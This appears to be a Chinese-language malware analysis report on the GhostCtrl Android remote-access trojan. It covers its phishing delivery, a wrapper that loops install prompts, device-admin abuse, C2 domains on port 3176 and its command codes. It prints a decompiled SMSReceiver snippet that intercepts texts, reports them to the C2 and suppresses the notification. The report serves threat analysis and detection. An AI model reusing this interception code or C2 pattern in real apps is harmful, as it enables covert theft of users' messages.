# [事件] GhostCtrl多功能安卓远控伪装热门游戏与通讯软件循环弹窗诱导通知监听与设备管理器案

* **攻击类型**：Android 多功能后门远控与锁屏勒索木马（Mobile RAT / Backdoor / Ransomware）· 商业远控 OmniRAT 衍生变体 + 外壳释放器循环强迫安装 + 设备管理器/无障碍/通知操控提权
* **活跃时间与地区**：2017 年 7 月 17 日披露（2017 年 8 月 6 日更新攻击向量说明）· 关联以色列医院 `RETADUP` 蠕虫攻击基础设施，并面向企业 BYOD 与全球终端通过钓鱼邮件扩散
* **涉事软件与样本**：
  * **恶意家族与检出名**：`GhostCtrl`（Trend Micro 检出为 `ANDROIDOS_GHOSTCTRL.OPS` / `ANDROIDOS_GHOSTCTRL.OPSA`），演进出 3 个版本（v1、v2、v3）；系商业跨平台远控 `OmniRAT`（终身授权售价 25–75 美元）的衍生变体
  * **伪装应用名与系统伪装包名**：`App`、`MMS`、`whatsapp`、`Pokemon GO`；主后门 APK 通常无桌面图标，内部功能常命名为 `com.android.engine` 以伪装成合法系统应用
  * **关联 C2 域名与端口**：托管于 `RETADUP` 蠕虫的 C&C 基础设施；通过 Socket 连接动态域名（端口 `3176`），包括 `hef--klife[.]ddns.net`、`f--klife[.]ddns[.]net`、`php[.]no-ip[.]biz`、`ayalove[.]no-ip[.]biz`（分析时多个动态域名解析至同一 C&C IP）
  * **高危权限与能力**：设备管理员权限（Device Administrator）、无障碍开启指令（`Set the accessibility to TRUE`）、自定义通知与桌面快捷方式、短信广播拦截（`abortBroadcast()`）、后台音视频窃录、Root 提权与重置锁屏密码勒索

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：关联 `RETADUP` 基础设施与社工钓鱼邮件投递伪装应用

* **行为序列与强迫交互**：
  1. 攻击者在以色列医院爆发的 `RETADUP` 窃密蠕虫攻击基础设施上同步托管 `GhostCtrl` Android 载荷，将桌面端蠕虫感染与移动端设备接管结合。
  2. 攻击者同时投递带有社会工程学话术的钓鱼邮件，通过邮件中的恶意 URL 诱导潜在受害者下载伪装成热门游戏或系统通讯工具（`App`、`MMS`、`whatsapp`、`Pokemon GO`）的恶意 APK。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：外壳封装器释放隐藏载荷并循环死磕安装提示

* **行为序列与强迫交互**：
  1. 受害者运行伪装应用（外层封装器 Wrapper APK）后，程序从资源文件中提取并 Base64 解码出内嵌的真正恶意 APK（第 3 版更在 `assets` 目录中隐藏加壳 APK、DEX 与 ELF 文件，运行时逐级解包并动态解密主后门 APK 的字符串与 API 调用）。
  2. 外壳 APK 动态触发安装请求页面（`"ask for install page"`），诱导用户安装无桌面图标的主恶意 APK。
  3. 强迫交互机制极难规避：即使用户点击取消安装确认提示，外壳 APK 仍会**立即重新弹出**安装请求页面形成循环，直到用户妥协完成安装；随后外壳 APK 启动后台服务使主后门 APK 持续驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：诱夺设备管理员权限、无障碍控制及持久化提权

* **行为序列与强迫交互**：
  1. 主恶意 APK（常命名包/组件为 `com.android.engine` 冒充合法系统组件）启动后，依托内置框架（v1 起即具备、v2 进一步增强代码实现）循环弹窗或持续申请 Android 设备管理员权限（Device Administrator），获取系统级管理与防卸载能力。
  2. 在第 2 版及第 3 版迭代中，远控指令进一步扩展了对无障碍设置（可执行将无障碍置为 `TRUE` 的远控指令）与本地 Root 提权漏洞利用模块的支持，实现深度系统控制。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：全功能远控窃密、通知/快捷方式伪造、静默录音录像与锁屏勒索

* **行为序列与强迫交互**：
  1. 主后门通过 `new Socket("hef--klife[.]ddns.net", 3176)` 等动态 DNS 地址连接 C&C 服务器，接收加密指令并在本地解密；指令体系分为 `ACTION CODE` + `Object DATA`、整数型窃密指令以及自定义指令（如 `account`、`audioManager`、`clipboard`）。
  2. **隐蔽窃密与短信拦截**：窃取通话记录、短信、通讯录、手机号、SIM 卡序列号、位置、浏览器书签与搜索历史、Android 版本、用户名、Wi-Fi/电量/蓝牙/音频状态、UiMode、传感器、摄像头数据、服务进程、活动信息与壁纸；注册 `SMSReceiver` 拦截指定号码或新到达短信并通过 `abortBroadcast()` 阻断系统通知，上传后删除本地痕迹；在特定时间静默录制音频/语音，或创建定时任务利用摄像头拍照及录制视频（`mp4`）加密上传。
  3. **强迫交互、欺骗通知与勒索变现**：支持远控自定义系统通知栏内容与样式及桌面快捷方式链接；可写入剪贴板内容、拨打电话或挂断正在进行的通话、触发文本转语音（TTS）与震动模式、控制红外发射器、执行指定 Shell 命令（`ACTION CODE = 79`）并回传结果；第 2 版还具备移动勒索软件（mobile ransomware）能力，可强制锁定设备屏幕并重置锁屏密码实施勒索。

![阶段 4 实景（报告原图）：GhostCtrl 反编译代码片段，SMSReceiver 在拦截短信并以 ACTION=73 上报后调用 abortBroadcast() 阻断短信广播](../../../../assets/report_screenshots/p1_perm/www-trendmicro-com-6906ecd39f_8b650f4d.png)

* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（恶意软件支持通过远控指令动态定制任意虚假状态栏通知与快捷方式内容）。

---

### 真实样本静态逆向与代码对抗特征

* **OmniRAT 同源痕迹与三代演进**：
  * 第 3 版 `resources.arsc` 文件中残留指示其为商业远控 `OmniRAT` 衍生变体的字符串标记；主后门常用 `com.android.engine` 冒充系统应用。
  * **v1**：具备获取设备管理员权限的框架，尚无功能 Action Code。
  * **v2**：引入完整 `ACTION CODE` 指令集与设备管理员申请代码，新增锁屏改密勒索、设备 Root 提权及定时摄像头录像（`mp4`）上传。
  * **v3**：在 `assets` 目录隐藏加壳 APK、DEX 与 ELF 文件；外层释放加壳 APK 后解出主 APK 与 DEX/ELF，在运行时动态解密字符串与 API 调用以对抗静态查杀。
* **核心 `SMSReceiver` 短信拦截与广播阻断反编译代码**（对应报告 Figure 3）：

```java
public class SMSReceiver extends BroadcastReceiver {
    public SMSReceiver() {
        super();
    }

    public void onReceive(Context arg7, Intent arg8) {
        try {
            if(Build$VERSION.SDK_INT < 4) {
                return;
            }

            SmsMessage v0_1 = SmsMessage.createFromPdu(arg8.getExtras().get("pdus")[0]);
            Action v1 = new Action();
            v1.ACTION = 73;
            v1.DATA = new String[]{v0_1.getDisplayMessageBody(), v0_1.getDisplayOriginatingAddress(),
                    String.valueOf(v0_1.getTimestampMillis())};
            b.a(v1);
            this.setResultData(null);
            this.abortBroadcast();
        }
        catch(Exception v0) {
            d.a(v0.getMessage());
        }
    }
}
```

* **披露的远控 `ACTION CODE` 与自定义指令映射**：
  * `ACTION CODE = 10, 11`：控制 Wi-Fi 开关状态；`34`：实时监控手机传感器数据；`37`：设置 `UiMode`（夜间/车载模式）；`41`：控制震动模式与时长；`46`：下载图片设为壁纸；`48–52`：列举目录文件并上传、删除、重命名、上传指定文件、新建目录；`60`：调用文本转语音（TTS）；`62`：向指定号码发送自定义 SMS/MMS；`68`：清除浏览器历史；`70`：删除短信；`74`：下载文件；`75`：拨打指定电话；`77`：按指定 URI 打开活动视图（浏览器、地图、拨号界面等）；`78`：控制系统红外发射器；`79`：执行指定 Shell 命令并回传输出。
  * **自定义指令**：清除/重置指定账户密码、播放音效、指定剪贴板内容、自定义通知与快捷方式样式及内容、控制蓝牙搜索并连接其他设备、将无障碍置为 `TRUE` 并挂断当前通话。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Android Backdoor GhostCtrl Can Silently Record Your Audio, Video, and More](https://www.trendmicro.com/zh_hk/research/17/g/android-backdoor-ghostctrl-can-silently-record-your-audio-video-and-more.html)
